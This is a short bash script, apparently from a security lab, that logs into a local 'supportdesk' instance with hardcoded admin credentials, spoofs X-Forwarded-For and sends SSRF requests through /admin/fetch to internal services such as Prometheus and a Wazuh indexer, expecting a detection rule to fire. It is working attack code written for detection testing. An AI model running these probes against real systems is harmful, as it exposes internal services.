#!/usr/bin/env bash
# Attack 05: SSRF (plan docs/attack-plans/05-ssrf.md).
# Target: the local dockerized instance only. Internal/loopback targets only,
# never an external host. Educational use.
#
# Usage: scripts/attacks/05-ssrf.sh [base_url]

set -euo pipefail

BASE_URL="${1:-http://localhost:3000}"
IP="198.51.100.25"
COOKIES="$(mktemp)"
trap 'rm -f "$COOKIES"' EXIT

fetch () { curl -s -o /dev/null -w "  %-35s HTTP %{http_code}\n" \
  -H "X-Forwarded-For: $IP" -b "$COOKIES" --data-urlencode "url=$1" "$BASE_URL/admin/fetch"; }

echo "Attack 05 - SSRF on /admin/fetch (srcip $IP)"

# /admin/fetch requires an admin session
curl -s -o /dev/null -c "$COOKIES" -H "X-Forwarded-For: $IP" \
  -d 'email=admin@supportdesk.local&password=Admin_123' "$BASE_URL/login"

echo "Forcing the server to reach internal stack services -> rule 100500"
fetch "http://prometheus:9090"
fetch "http://wazuh.indexer:9200"
fetch "http://127.0.0.1:3000/metrics"

echo "Done. Expected: 100500 (level 10) on each, matched on target_host."
